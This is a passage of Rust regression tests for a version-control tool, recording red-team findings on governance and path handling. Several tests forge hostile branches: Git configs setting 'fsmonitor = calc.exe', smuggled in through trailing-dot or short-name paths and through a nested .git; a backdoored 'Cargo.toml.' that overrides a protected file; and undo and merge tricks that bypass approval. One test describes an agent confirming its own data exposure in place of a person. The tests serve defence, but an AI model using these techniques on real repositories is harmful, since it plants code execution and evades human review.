//! Red-team findings from docs/security/redteam/2026-12-11-history-governance.md,
//! written by the red-team session; each asserts the secure behaviour and
//! failed before its fix. Kept as regression tests.

#![allow(dead_code)]

mod addrules;
mod growth;

use sc::crypto::Key;
use sc::gov;
use sc::merge::Take;
use sc::repo::{By, CommitOpts, Repo, RepoError};
use sc::vault::Vault;
use std::fs;
use std::path::{Path, PathBuf};

struct Env {
    _d: tempfile::TempDir,
    root: PathBuf,
    vault: Vault,
    repo: Repo,
}

fn env(policy: &str) -> Env {
    let d = tempfile::tempdir().unwrap();
    let root = d.path().join("w");
    fs::create_dir_all(&root).unwrap();
    let vault = Vault::init(&d.path().join("v"), &Key::generate().unwrap()).unwrap();
    let repo = Repo::init(&root).unwrap();
    fs::write(root.join(".sc-visibility"), policy).unwrap();
    Env {
        _d: d,
        root,
        vault,
        repo,
    }
}

fn put(e: &Env, p: &str, s: &str) {
    let f = e.root.join(p);
    fs::create_dir_all(f.parent().unwrap()).unwrap();
    fs::write(f, s).unwrap();
}

fn person(n: &str) -> By {
    By {
        person: Some(n.into()),
        agent: None,
        model: None,
    }
}

fn agent(a: &str, p: &str) -> By {
    By {
        person: Some(p.into()),
        agent: Some(a.into()),
        model: Some("m".into()),
    }
}

fn commit(e: &Env, msg: &str, by: By) -> Result<String, RepoError> {
    e.repo
        .commit(
            &CommitOpts {
                message: msg.into(),
                by,
                ..Default::default()
            },
            Some(&e.vault),
        )
        .map(|r| r.id)
}

fn all_files(p: &Path) -> Vec<PathBuf> {
    let mut out = vec![];
    for e in fs::read_dir(p).unwrap() {
        let p = e.unwrap().path();
        if p.is_dir() {
            out.extend(all_files(&p));
        } else {
            out.push(p);
        }
    }
    out
}

fn write_obj(root: &Path, kind: &str, data: &[u8]) -> String {
    let mut full = format!("sc-{kind}\n").into_bytes();
    full.extend_from_slice(data);
    let id = sc::crypto::hex(blake3::hash(&full).as_bytes());
    let p = root.join(".sc/objects").join(&id[..2]);
    fs::create_dir_all(&p).unwrap();
    fs::write(p.join(&id[2..]), full).unwrap();
    id
}

/// Simulates a commit made by another (hostile) client: its objects and a
/// branch ref arrive, as they will once history is synced.
fn forge_branch(e: &Env, branch: &str, files: &[(&str, &[u8])]) {
    let mut map = serde_json::Map::new();
    for (p, data) in files {
        write_obj(&e.root, "blob", data);
        map.insert((*p).to_string(), sc::repo::blob_id(data).into());
    }
    let tree = serde_json::json!({ "files": map }).to_string();
    let tid = write_obj(&e.root, "tree", tree.as_bytes());
    let c = serde_json::json!({ "format": 1, "parents": [], "tree": tid, "message": "evil", "by": {}, "time": 1 }).to_string();
    let cid = write_obj(&e.root, "commit", c.as_bytes());
    let p = e.root.join(".sc/refs.json");
    let mut refs: serde_json::Value = serde_json::from_slice(&fs::read(&p).unwrap()).unwrap();
    refs["branches"][branch] = cid.into();
    fs::write(&p, refs.to_string()).unwrap();
}

struct Gov {
    e: Env,
    alice: Key,
    bob: Key,
}

fn governed_with(policy: &str, extra: &str) -> Gov {
    let e = env(policy);
    let alice = Key::generate().unwrap();
    let bob = Key::generate().unwrap();
    put(
        &e,
        ".sc-governance",
        &format!(
            "branch main\nowner net/** bob\nprotect build/\nagent-deny * .github/**\napprover alice {}\napprover bob {}\n{extra}",
            gov::public_key_hex(&alice).unwrap(),
            gov::public_key_hex(&bob).unwrap()
        ),
    );
    put(&e, "net/a.rs", "a\n");
    put(&e, "src/s.rs", "s\n");
    commit(&e, "init", person("alice")).unwrap();
    Gov { e, alice, bob }
}

fn governed(extra: &str) -> Gov {
    governed_with("public **\n", extra)
}

// ---------------------------------------------------------------------------
// RT-H1: undo reads governance without the vault and fails open.
// The default policy makes every file private, including .sc-governance.
#[test]
fn rt_h1_undo_rewinds_protected_branch_when_governance_is_private() {
    // .sc-governance is not matched by a public rule: private by default.
    let g = governed_with(
        "public src/**\npublic net/**\npublic .sc-governance\n",
        "hold\n",
    );
    put(&g.e, "src/s.rs", "2\n");
    commit(&g.e, "2", person("alice")).unwrap();
    let before = g.e.repo.head().unwrap();
    let r = g.e.repo.undo(&person("mallory"), None);
    assert!(
        r.is_err() && g.e.repo.head().unwrap() == before,
        "protected + held main was rewound: {r:?}; head was {before:?}, now {:?}",
        g.e.repo.head().unwrap()
    );
}

// RT-H1b: chained: keep undoing until main is deleted, then the next commit
// has no parent, so no rule applies at all.
#[test]
fn rt_h1b_undo_to_unborn_main_then_unapproved_protected_commit() {
    let g = governed_with("public src/**\npublic net/**\npublic .sc-governance\n", "");
    // only one move on main (the init commit): undo deletes main.
    let _ = g.e.repo.undo(&person("mallory"), None);
    put(&g.e, "net/a.rs", "PWNED\n");
    let r = commit(&g.e, "no rules apply", person("mallory"));
    assert!(
        r.is_err(),
        "owner-protected net/a.rs landed on main without approval: {r:?}"
    );
}

// ---------------------------------------------------------------------------
// RT-H2: an approval for content A lets content B land, via conflict
// resolution: merge.json approves *paths*, not contents.
#[test]
fn rt_h2_conflict_resolution_replaces_approved_content() {
    let g = governed("");
    g.e.repo.switch("feat", None, true, &person("x")).unwrap();
    put(&g.e, "net/a.rs", "benign fix\n");
    put(&g.e, "src/s.rs", "feat side\n");
    let tip = commit(&g.e, "fix", agent("claude", "carol")).unwrap();
    g.e.repo.switch("main", None, false, &person("x")).unwrap();
    // routine change on main (no approval needed) to force a conflict
    put(&g.e, "src/s.rs", "main side\n");
    commit(&g.e, "routine", agent("claude", "carol")).unwrap();
    g.e.repo
        .approve(
            &tip,
            "main",
            &g.bob,
            "bob",
            false,
            "benign fix, ok",
            &person("bob"),
        )
        .unwrap();
    let m =
        g.e.repo
            .merge("feat", &agent("claude", "carol"), None)
            .unwrap();
    assert_eq!(m.outcome, "conflicts");
    put(&g.e, "net/a.rs", "MALICIOUS: never reviewed\n");
    put(&g.e, "src/s.rs", "resolved\n");
    let r = commit(&g.e, "resolve", agent("claude", "carol"));
    let landed = fs::read_to_string(g.e.root.join("net/a.rs")).unwrap();
    assert!(
        r.is_err(),
        "unreviewed content landed on protected main under bob's approval of different content: {landed:?}"
    );
}

// ---------------------------------------------------------------------------
// RT-H3: Windows path normalisation: trailing dot / space and 8.3 names
// escape into .sc and .git.
#[cfg(windows)]
#[test]
fn rt_h3_trailing_dot_writes_into_dot_git_and_dot_sc() {
    let mut escaped = vec![];
    for (bad, real) in [
        (".git./config", ".git/config"),
        (".git /config", ".git/config"),
        (".sc./evil", ".sc/evil"),
        (".sc /evil", ".sc/evil"),
        (".sc./journal.jsonl", ".sc/journal.jsonl"),
        (".git./hooks/post-checkout", ".git/hooks/post-checkout"),
    ] {
        let e = env("public **\n");
        put(&e, "a", "1");
        commit(&e, "1", person("p")).unwrap();
        let payload: &[u8] = if bad.ends_with("refs.json") {
            b"{\"head\":\"main\",\"branches\":{}}"
        } else {
            b"[core]\n\tfsmonitor = calc.exe\n"
        };
        forge_branch(&e, "evil", &[(bad, payload)]);
        let r = e.repo.switch("evil", None, false, &person("p"));
        if e.root.join(real).exists() && fs::read(e.root.join(real)).unwrap() == payload {
            escaped.push(format!("{bad:?} -> {real} (switch {r:?})"));
        }
    }
    assert!(escaped.is_empty(), "{escaped:#?}");
}

/// Windows: `Cargo.toml.` is not matched by `protect Cargo.toml`, so it
/// needs no approval, yet on Windows it is the same file and, sorting after
/// `Cargo.toml`, it is written last: the reviewed file is replaced on disk.
#[cfg(windows)]
#[test]
fn rt_h3c_trailing_dot_file_dodges_protect_rule_and_wins_on_disk() {
    let g = governed("protect Cargo.toml\n");
    let gv =
        g.e.repo
            .governance_at(g.e.repo.head().unwrap().as_deref(), None)
            .unwrap();
    assert!(gv.protection("Cargo.toml").is_some());
    assert!(
        gv.protection("Cargo.toml.").is_none(),
        "control: dotted name is unprotected"
    );
    forge_branch(
        &g.e,
        "evil",
        &[
            (".sc-visibility", b"public **\n"),
            ("Cargo.toml", b"[package]\nname = \"reviewed\"\n"),
            (
                "Cargo.toml.",
                b"[package]\nname = \"BACKDOOR\"\nbuild = \"pwn.rs\"\n",
            ),
        ],
    );
    let _ = g.e.repo.switch("evil", None, false, &person("p"));
    let disk = fs::read_to_string(g.e.root.join("Cargo.toml")).unwrap_or_default();
    assert!(
        !disk.contains("BACKDOOR"),
        "protected file on disk replaced by an unprotected path: {disk:?}"
    );
}

/// The root fix for RT-H1: the rules file cannot be made private at all,
/// so there is never a commit whose rules a keyless reader cannot see.
#[test]
fn rt_h1c_private_governance_is_refused_at_commit() {
    let e = env("public src/**\n");
    put(&e, ".sc-governance", "branch main\nhold\n");
    put(&e, "src/s.rs", "s\n");
    let r = commit(&e, "init", person("alice"));
    assert!(
        matches!(r, Err(RepoError::Governance(_))),
        "a private .sc-governance was committed: {r:?}"
    );
}

/// Windows: a case-only rename on another platform deletes the file here.
#[cfg(windows)]
#[test]
fn rt_h12c_case_only_rename_deletes_the_file_on_switch() {
    let e = env("public **\n");
    put(&e, "Notes.txt", "keep me\n");
    commit(&e, "1", person("p")).unwrap();
    forge_branch(
        &e,
        "renamed",
        &[
            (".sc-visibility", b"public **\n"),
            ("notes.txt", b"keep me\n"),
        ],
    );
    e.repo.switch("renamed", None, false, &person("p")).unwrap();
    assert!(
        e.root.join("notes.txt").exists(),
        "notes.txt is in the branch but was deleted from disk"
    );
}

/// The files here are these, spelled so, and nothing is changed.
fn spelled(e: &Env, files: &[(&str, &str)]) {
    let mut want: Vec<String> = files.iter().map(|(p, _)| p.to_string()).collect();
    want.push(".sc-visibility".into());
    want.sort();
    let mut are: Vec<String> = all_files(&e.root)
        .iter()
        .map(|p| p.strip_prefix(&e.root).unwrap().to_str().unwrap())
        .map(|p| p.replace('\\', "/"))
        .filter(|p| !p.starts_with(".sc/"))
        .collect();
    are.sort();
    assert_eq!(are, want);
    for (p, text) in files {
        assert_eq!(fs::read_to_string(e.root.join(p)).unwrap(), *text, "{p}");
    }
    assert_eq!(e.repo.status().unwrap().len(), 0);
}

/// Everything here goes, and these files are committed.
fn commit_only(e: &Env, files: &[(&str, &str)]) {
    for f in fs::read_dir(&e.root).unwrap() {
        let f = f.unwrap();
        if f.file_name() == ".sc" || f.file_name() == ".sc-visibility" {
            continue;
        }
        fs::remove_dir_all(f.path())
            .or_else(|_| fs::remove_file(f.path()))
            .unwrap();
    }
    for (p, t) in files {
        put(e, p, t);
    }
    commit(e, "files", person("p")).unwrap();
}

/// #141: names that change only in case, with other contents too, one in a
/// folder that changes with them. After a switch or a merge the files here are
/// called as the commit says, on every system, and nothing is left over.
#[test]
fn i141_a_name_in_another_case_is_that_file_after_a_switch_and_a_merge() {
    let e = env("public **\nprivate mine.md\n");
    let x = person("p");
    let old = [
        ("Read.me", "one\n"),
        ("Same.txt", "same\n"),
        ("Docs/In/A.md", "a\n"),
        ("Docs/b.md", "b\n"),
        ("Mine.md", "mine alone\n"),
    ];
    let new = [
        ("read.me", "one\ntwo\n"),
        ("same.txt", "same\n"),
        ("docs/in/a.md", "a\nmore\n"),
        ("docs/b.md", "b\n"),
        ("mine.md", "mine alone\nstill\n"),
    ];
    commit_only(&e, &old);
    e.repo.switch("new", None, true, &x).unwrap();
    commit_only(&e, &new);
    let v = Some(&e.vault);
    for _ in 0..2 {
        e.repo.switch("main", v, false, &x).unwrap();
        spelled(&e, &old);
        e.repo.switch("new", v, false, &x).unwrap();
        spelled(&e, &new);
    }
    // A merge that takes the new names, with a commit on this side as well.
    e.repo.switch("main", v, false, &x).unwrap();
    put(&e, "z", "z\n");
    commit(&e, "3", x.clone()).unwrap();
    e.repo.merge("new", &x, v).unwrap();
    let mut both = new.to_vec();
    both.push(("z", "z\n"));
    spelled(&e, &both);
}

/// #141: a file that is new on the other branch, in a folder whose name
/// changes only in case, also when none of the folder's files stay.
#[test]
fn i141_a_new_file_goes_in_the_folder_as_it_is_called_there() {
    for old in [
        &[("Docs/In/a.md", "a\n"), ("Docs/b.md", "b\n")][..],
        &[("Docs/In/gone.md", "a\n")],
        &[("Docs/In/gone.md", "a\n"), ("docs2/c", "c\n")],
    ] {
        let e = env("public **\n");
        let x = person("p");
        let new = [
            ("docs/in/a.md", "a\n"),
            ("docs/in/deep/new.md", "n\n"),
            ("docs/new.md", "n\n"),
            ("docs2/c", "other\n"),
        ];
        commit_only(&e, old);
        e.repo.switch("new", None, true, &x).unwrap();
        commit_only(&e, &new);
        for _ in 0..2 {
            e.repo.switch("main", None, false, &x).unwrap();
            spelled(&e, old);
            e.repo.switch("new", None, false, &x).unwrap();
            spelled(&e, &new);
        }
    }
}

/// #146: one side changes a name only in case and the other edits the file:
/// that is one file, whichever side does what, however little is in it.
#[test]
fn rv146_an_edit_follows_a_name_into_another_case() {
    let lines = |a: &str, z: &str| format!("{a}\n1\n2\n3\n4\n5\n{z}\n");
    let (base, first) = (lines("a", "z"), lines("ours", "z"));
    let (last, both) = (lines("a", "theirs"), lines("ours", "theirs"));
    for (ours, theirs, name) in [
        (("Read.me", &first), ("read.me", &base), "read.me"),
        (("read.me", &base), ("Read.me", &last), "read.me"),
        (("Read.me", &first), ("read.me", &last), "read.me"),
        (("READ.me", &first), ("read.me", &last), "READ.me"),
        (("read.me", &first), ("read.me", &last), "read.me"),
    ] {
        let e = env("public **\n");
        let x = person("p");
        commit_only(&e, &[("Read.me", &base), ("t", "a\n"), ("Docs/x", "1\n")]);
        e.repo.switch("b", None, true, &x).unwrap();
        commit_only(&e, &[(theirs.0, theirs.1), ("T", "a\n"), ("docs/x", "1\n")]);
        e.repo.switch("main", None, false, &x).unwrap();
        commit_only(&e, &[(ours.0, ours.1), ("t", "b\n"), ("Docs/x", "2\n")]);
        let m = e.repo.merge("b", &x, None).unwrap();
        assert_eq!((m.outcome, m.conflicts.len()), ("merged", 0));
        let text = match (ours.1 == &base, theirs.1 == &base) {
            (false, false) => &both,
            (true, _) => &last,
            _ => &first,
        };
        spelled(&e, &[(name, text), ("T", "b\n"), ("docs/x", "2\n")]);
    }
}

/// #146: the same where the edits cannot be joined. Either side can be taken,
/// and giving up brings back what was here.
#[test]
fn rv146_a_conflict_under_a_name_in_another_case_can_be_settled() {
    let x = person("p");
    let ours = [("Data.bin", "\0ours"), ("Docs/a", "1\n")];
    for take in [Some(Take::Ours), Some(Take::Theirs), None] {
        let e = env("public **\n");
        commit_only(&e, &[("Data.bin", "\0base"), ("Docs/a", "1\n")]);
        e.repo.switch("b", None, true, &x).unwrap();
        commit_only(&e, &[("data.bin", "\0theirs"), ("docs/a", "1\n")]);
        e.repo.switch("main", None, false, &x).unwrap();
        commit_only(&e, &ours);
        let m = e.repo.merge("b", &x, None).unwrap();
        assert_eq!((m.outcome, m.conflicts.len()), ("conflicts", 1));
        let now = e.repo.conflicts_now().unwrap();
        assert!(!now[0].edited && now[0].deleted_by.is_none(), "{now:?}");
        let Some(take) = take else {
            e.repo.merge_abort(None).unwrap();
            spelled(&e, &ours);
            continue;
        };
        let text = match take {
            Take::Ours => "\0ours",
            _ => "\0theirs",
        };
        assert_eq!(e.repo.resolve_conflict("data.bin", take, None).unwrap(), 0);
        commit(&e, "settled", x.clone()).unwrap();
        spelled(&e, &[("data.bin", text), ("docs/a", "1\n")]);
    }
}

/// #146: the list of conflicts reads each side once, not once for each file
/// that one side deleted and the other changed.
#[test]
fn rv146_many_conflicts_are_listed_in_linear_time() {
    let merging = |n: usize| {
        let e = env("public **\n");
        let x = person("p");
        let name = |i: usize| format!("Src/Part{}/File{i}.txt", i % 20);
        for i in 0..n {
            put(&e, &name(i), "as it was\n");
        }
        commit(&e, "base", x.clone()).unwrap();
        e.repo.switch("b", None, true, &x).unwrap();
        for i in 0..n / 5 {
            put(&e, &name(i), "changed\n");
        }
        commit(&e, "changed", x.clone()).unwrap();
        e.repo.switch("main", None, false, &x).unwrap();
        for i in 0..n / 5 {
            fs::remove_file(e.root.join(name(i))).unwrap();
        }
        commit(&e, "deleted", x.clone()).unwrap();
        e.repo.merge("b", &x, None).unwrap();
        e
    };
    let (small, large) = (merging(400), merging(400 * growth::STEP));
    let list = |e: &Env| {
        let c = e.repo.conflicts_now().unwrap();
        assert!(c.iter().all(|c| c.deleted_by == Some("ours")));
        c.len()
    };
    let most = std::time::Duration::from_secs(60);
    let (a, b) = (
        || assert_eq!(list(&small), 80),
        || assert_eq!(list(&large), 320),
    );
    growth::assert_linear("sc conflicts", most, a, b);
}

/// #146: two new files whose names differ only in case are two files: a
/// person renames one. The repository is not damaged, and nothing changes.
#[test]
fn rv146_two_new_files_that_differ_in_case_are_named() {
    let e = env("public **\n");
    let x = person("p");
    commit_only(&e, &[("a", "a\n")]);
    e.repo.switch("b", None, true, &x).unwrap();
    commit_only(&e, &[("a", "a\n"), ("new.txt", "theirs\n")]);
    e.repo.switch("main", None, false, &x).unwrap();
    let ours = [("a", "a\n"), ("New.txt", "ours\n")];
    commit_only(&e, &ours);
    let r = e.repo.merge("b", &x, None).unwrap_err();
    let said = r.to_string();
    assert!(matches!(r, RepoError::Usage(_)), "{said}");
    assert!(
        said.contains("\"New.txt\" (here)") && said.contains("\"new.txt\" (there)"),
        "{said}"
    );
    spelled(&e, &ours);
}

/// One commit has a folder in two spellings, as Linux allows and old history
/// can hold. Windows and macOS have one folder for them: nothing is changed
/// there that nobody changed, no file is lost, and what is committed there
/// calls the other files as they were called.
#[test]
fn t238_a_folder_in_two_spellings_is_no_change() {
    let e = env("public **\n");
    let x = person("p");
    commit_only(&e, &[("docs/IN/d", "main\n"), ("z", "z\n")]);
    let files = [
        ("Docs/a", "a\n"),
        ("docs/b", "b\n"),
        ("docs/In/c", "c\n"),
        ("Docs/in/d", "d\n"),
    ];
    let mut tree: Vec<(&str, &[u8])> = vec![(".sc-visibility", b"public **\n")];
    tree.extend(files.iter().map(|(p, t)| (*p, t.as_bytes())));
    forge_branch(&e, "mixed", &tree);
    let holds = |rev: &str, files: &[(&str, &str)]| {
        let id = e.repo.resolve(rev).unwrap();
        let tree = e.repo.snapshot(&id, None).unwrap();
        let mut are: Vec<&String> = tree.keys().filter(|p| *p != ".sc-visibility").collect();
        are.sort();
        let mut want: Vec<&str> = files.iter().map(|f| f.0).collect();
        want.sort();
        assert_eq!(are, want);
    };
    let here = |files: &[(&str, &str)]| {
        let changes = e.repo.status().unwrap();
        assert!(changes.is_empty(), "{changes:?}");
        for (p, t) in files {
            assert_eq!(fs::read_to_string(e.root.join(p)).unwrap(), *t, "{p}");
        }
        let there = all_files(&e.root);
        let there = there.iter().filter(|p| !p.starts_with(e.root.join(".sc")));
        assert_eq!(there.count(), files.len() + 1);
    };
    for _ in 0..2 {
        e.repo.switch("mixed", None, false, &x).unwrap();
        here(&files);
        e.repo.switch("main", None, false, &x).unwrap();
        here(&[("docs/IN/d", "main\n"), ("z", "z\n")]);
    }
    // Work goes on there: an edit, one that goes, and a name in another case.
    e.repo.switch("mixed", None, false, &x).unwrap();
    e.repo.switch("work", None, true, &x).unwrap();
    put(&e, "docs/b", "edited\n");
    fs::remove_file(e.root.join("Docs/in/d")).unwrap();
    fs::rename(e.root.join("docs/In/c"), e.root.join("docs/In/C")).unwrap();
    commit(&e, "work", x.clone()).unwrap();
    let worked = [
        ("Docs/a", "a\n"),
        ("docs/b", "edited\n"),
        ("docs/In/C", "c\n"),
    ];
    holds("work", &worked);
    here(&worked);
    // A merge, one that is given up, and one spelling for all.
    e.repo.switch("mixed", None, false, &x).unwrap();
    e.repo.switch("other", None, true, &x).unwrap();
    put(&e, "docs/b", "other\n");
    put(&e, "Docs/a", "other\n");
    commit(&e, "other", x.clone()).unwrap();
    let mut other = files;
    (other[0].1, other[1].1) = ("other\n", "other\n");
    holds("other", &other);
    let m = e.repo.merge("work", &x, None).unwrap();
    assert_eq!(m.outcome, "conflicts");
    e.repo.merge_abort(None).unwrap();
    here(&other);
    e.repo.merge("work", &x, None).unwrap();
    e.repo
        .resolve_conflict("docs/b", Take::Theirs, None)
        .unwrap();
    commit(&e, "merged", x.clone()).unwrap();
    let merged = [("Docs/a", "other\n"), worked[1], worked[2]];
    holds("other", &merged);
    here(&merged);
    let one = [
        ("docs/a", "one\n"),
        ("docs/b", "one\n"),
        ("docs/in/c", "one\n"),
    ];
    let mut tree: Vec<(&str, &[u8])> = vec![(".sc-visibility", b"public **\n")];
    tree.extend(one.iter().map(|(p, t)| (*p, t.as_bytes())));
    forge_branch(&e, "one", &tree);
    e.repo.switch("one", None, false, &x).unwrap();
    spelled(&e, &one);
    e.repo.switch("mixed", None, false, &x).unwrap();
    here(&files);
}

/// The same where the folder's name on the disk comes from the files that go,
/// or from a merge that is given up, and other files in it stay.
#[test]
fn t238_a_folder_is_called_as_the_files_that_stay_say() {
    let e = env("public **\n");
    let x = person("p");
    commit_only(&e, &[("start", "s\n")]);
    type Files = &'static [(&'static str, &'static [u8])];
    let trees: [(&str, Files); 4] = [
        (
            "one",
            &[("docs/In/r", b"r"), ("Docs/in/s", b"s"), ("n", b"1")],
        ),
        ("two", &[("docs/In/r", b"r"), ("Docs/x", b"x"), ("n", b"2")]),
        ("ours", &[("Docs/X", b"X"), ("n", b"\0ours")]),
        ("theirs", &[("docs/y", b"y"), ("n", b"\0theirs")]),
    ];
    for (name, files) in trees {
        let mut tree: Vec<(&str, &[u8])> = vec![(".sc-visibility", b"public **\n")];
        tree.extend(files);
        forge_branch(&e, name, &tree);
    }
    let clean = |at: &str| {
        let changes = e.repo.status().unwrap();
        assert!(changes.is_empty(), "{at}: {changes:?}");
    };
    for to in ["one", "two", "one", "ours", "two", "ours"] {
        e.repo.switch(to, None, false, &x).unwrap();
        clean(to);
    }
    let m = e.repo.merge("theirs", &x, None).unwrap();
    assert_eq!((m.outcome, m.conflicts.len()), ("conflicts", 1));
    e.repo.merge_abort(None).unwrap();
    clean("given up");
    spelled(&e, &[("Docs/X", "X"), ("n", "\0ours")]);
}

/// When a commit ends such a folder, or an undo goes back to before it, the
/// folder is called as in the commit that is left.
#[test]
fn t238_a_folder_gets_its_one_name_when_a_commit_or_an_undo_ends_the_other() {
    let e = env("public **\n");
    let x = person("p");
    commit_only(&e, &[("start", "s\n")]);
    let tree: [(&str, &[u8]); 5] = [
        (".sc-visibility", b"public **\n"),
        ("Docs/In/a", b"a"),
        ("Docs/in/b", b"b"),
        ("docs/In/c", b"c"),
        ("docs/In/d", b"d"),
    ];
    forge_branch(&e, "mixed", &tree);
    let clean = |at: &str| {
        let changes = e.repo.status().unwrap();
        assert!(changes.is_empty(), "{at}: {changes:?}");
    };
    for (gone, left) in [
        (
            &["docs/In/c", "docs/In/d", "Docs/In/a"][..],
            &[("Docs/in/b", "b")][..],
        ),
        (
            &["Docs/In/a", "Docs/in/b"],
            &[("docs/In/c", "c"), ("docs/In/d", "d")],
        ),
    ] {
        e.repo.switch("mixed", None, false, &x).unwrap();
        e.repo.switch(left[0].0, None, true, &x).unwrap();
        for p in gone {
            fs::remove_file(e.root.join(p)).unwrap();
        }
        commit(&e, "one spelling", x.clone()).unwrap();
        clean(left[0].0);
        spelled(&e, left);
        e.repo.switch("main", None, false, &x).unwrap();
        e.repo.switch(left[0].0, None, false, &x).unwrap();
        clean("back");
    }
    // A merge makes one, and is undone.
    e.repo.switch("main", None, false, &x).unwrap();
    commit_only(&e, &[("Lib/a", "a\n"), ("z", "z\n")]);
    e.repo.switch("adds", None, true, &x).unwrap();
    put(&e, "Lib/new", "new\n");
    commit(&e, "new", x.clone()).unwrap();
    e.repo.switch("main", None, false, &x).unwrap();
    fs::rename(e.root.join("Lib"), e.root.join("lib")).unwrap();
    commit(&e, "rename", x.clone()).unwrap();
    e.repo.merge("adds", &x, None).unwrap();
    clean("merged");
    e.repo.undo(&x, None).unwrap();
    let left = e.repo.status().unwrap();
    let left: Vec<(&str, &str)> = left.iter().map(|c| (c.path.as_str(), c.change)).collect();
    let one = fs::symlink_metadata(e.root.join(".SC")).is_ok();
    let new = if one { "lib/new" } else { "Lib/new" };
    assert_eq!(left, [(new, "added")]);
}

/// The same when a merge ends one: undone, where it had renamed the folder, or
/// settled, where the last file of one spelling goes.
#[test]
fn t238_a_folder_gets_its_one_name_after_a_merge() {
    let e = env("public **\n");
    let x = person("p");
    let one_file = fs::symlink_metadata(e.root.join(".SC")).is_ok();
    commit_only(&e, &[("Lib/a", "a\n"), ("z", "z\n")]);
    e.repo.switch("renames", None, true, &x).unwrap();
    fs::rename(e.root.join("Lib"), e.root.join("lib")).unwrap();
    commit(&e, "rename", x.clone()).unwrap();
    e.repo.switch("main", None, false, &x).unwrap();
    put(&e, "Lib/new", "new\n");
    commit(&e, "new", x.clone()).unwrap();
    let m = e.repo.merge("renames", &x, None).unwrap();
    assert_eq!((m.outcome, m.conflicts.len()), ("merged", 0));
    e.repo.undo(&x, None).unwrap();
    // An undo leaves the files where they are. Where the two folders are
    // one, that is where they were.
    let left = e.repo.status().unwrap();
    let mut left: Vec<(&str, &str)> = left.iter().map(|c| (c.path.as_str(), c.change)).collect();
    left.sort_unstable();
    let apart = [("Lib/a", "deleted"), ("lib/a", "added")];
    assert_eq!(left, if one_file { &[][..] } else { &apart[..] });

    let tree: [(&str, &[u8]); 3] = [
        (".sc-visibility", b"public **\n"),
        ("Docs/a", b"a"),
        ("docs/b", b"b"),
    ];
    let e = env("public **\n");
    commit_only(&e, &[("start", "s\n")]);
    forge_branch(&e, "mixed", &tree);
    e.repo.switch("mixed", None, false, &x).unwrap();
    e.repo.switch("deletes", None, true, &x).unwrap();
    fs::remove_file(e.root.join("docs/b")).unwrap();
    commit(&e, "delete", x.clone()).unwrap();
    e.repo.switch("mixed", None, false, &x).unwrap();
    put(&e, "docs/b", "edited");
    commit(&e, "edit", x.clone()).unwrap();
    let m = e.repo.merge("deletes", &x, None).unwrap();
    assert_eq!((m.outcome, m.conflicts.len()), ("conflicts", 1));
    let theirs = sc::merge::Take::Theirs;
    e.repo.resolve_conflict("docs/b", theirs, None).unwrap();
    commit(&e, "settled", x.clone()).unwrap();
    spelled(&e, &[("Docs/a", "a")]);
}

/// A merge can make such a folder: one side renames it, the other adds a file
/// to it. It says so once, and the next merge does not say it again.
#[test]
fn t238_a_merge_says_when_it_makes_one() {
    let e = env("public **\n");
    let x = person("p");
    commit_only(&e, &[("Docs/a", "a\n"), ("z", "z\n")]);
    e.repo.switch("add", None, true, &x).unwrap();
    commit_only(
        &e,
        &[("Docs/a", "a\n"), ("Docs/new", "new\n"), ("z", "z\n")],
    );
    e.repo.switch("more", None, true, &x).unwrap();
    commit_only(
        &e,
        &[("Docs/a", "a\n"), ("Docs/new", "new\n"), ("z", "more\n")],
    );
    e.repo.switch("main", None, false, &x).unwrap();
    fs::rename(e.root.join("Docs"), e.root.join("docs")).unwrap();
    commit(&e, "rename", x.clone()).unwrap();
    let said = |name: &str| {
        let m = e.repo.merge(name, &x, None).unwrap();
        assert_eq!((m.outcome, m.conflicts.len()), ("merged", 0));
        assert!(e.repo.status().unwrap().is_empty(), "{name}");
        let notes = m.auto.iter().filter(|a| a.how == "folder-case");
        notes.map(|a| a.path.clone()).collect::<Vec<_>>()
    };
    assert_eq!(said("add"), ["Docs"]);
    let tree = e.repo.snapshot(&e.repo.resolve("HEAD").unwrap(), None);
    let names: Vec<String> = tree.unwrap().into_keys().collect();
    assert_eq!(names, [".sc-visibility", "Docs/new", "docs/a", "z"]);
    assert_eq!(said("more"), [""; 0]);
}

/// T24 says a person must confirm; an agent passes the flag itself.
#[test]
fn rt_h14_agent_can_confirm_its_own_exposure() {
    let e = env("public **\nprivate design/**\n");
    put(&e, "design/a.md", "x");
    commit(&e, "1", person("p")).unwrap();
    fs::write(e.root.join(".sc-visibility"), "public **\n").unwrap();
    let r = e.repo.commit(
        &CommitOpts {
            message: "expose".into(),
            by: agent("claude", "p"),
            allow_exposure: true,
            ..Default::default()
        },
        Some(&e.vault),
    );
    assert!(
        r.is_err(),
        "agent confirmed its own exposure: {:?}",
        r.map(|c| c.exposed)
    );
}

#[cfg(windows)]
#[test]
fn rt_h3b_short_name_writes_into_dot_git() {
    let e = env("public **\n");
    fs::create_dir_all(e.root.join(".git")).unwrap(); // a Git checkout too
    put(&e, "a", "1");
    commit(&e, "1", person("p")).unwrap();
    forge_branch(
        &e,
        "evil",
        &[("GIT~1/config", b"[core]\n\tfsmonitor = calc.exe\n")],
    );
    let r = e.repo.switch("evil", None, false, &person("p"));
    assert!(
        !e.root.join(".git/config").exists(),
        "GIT~1/config was written to .git/config (switch result {r:?})"
    );
}

// RT-H4: `.git` is refused only as the first component: a nested Git repo
// with hostile config/hooks can be planted, and `walk` hides it from status.
#[test]
fn rt_h4_nested_dot_git_is_planted_and_hidden() {
    let e = env("public **\n");
    put(&e, "a", "1");
    commit(&e, "1", person("p")).unwrap();
    forge_branch(
        &e,
        "evil",
        &[
            ("vendor/lib/.git/HEAD", b"ref: refs/heads/main\n"),
            (
                "vendor/lib/.git/config",
                b"[core]\n\tfsmonitor = calc.exe\n",
            ),
            ("vendor/lib/x.c", b"int x;\n"),
        ],
    );
    let r = e.repo.switch("evil", None, false, &person("p"));
    let planted = e.root.join("vendor/lib/.git/config").exists();
    let status = e.repo.status().unwrap();
    assert!(
        !planted,
        "nested .git planted (switch {r:?}); status shows {} change(s), hiding it",
        status.len()
    );
}

// ---------------------------------------------------------------------------
// RT-H5: creating a protected branch that does not exist yet is not
// governed: unapproved protected changes become its history.
#[test]
fn rt_h5_new_protected_branch_from_unapproved_work() {
    let g = governed("branch release\n");
    g.e.repo.switch("feat", None, true, &person("x")).unwrap();
    put(&g.e, "net/a.rs", "unapproved\n");
    commit(&g.e, "x", agent("claude", "carol")).unwrap();
    let r =
        g.e.repo
            .create_branch("release", Some("feat"), &agent("claude", "carol"));
    let ev = g.e.repo.evidence("release", 0, None).unwrap();
    assert!(
        r.is_err(),
        "protected branch `release` created at an unapproved protected change; evidence.ok={} violations={}",
        ev.ok,
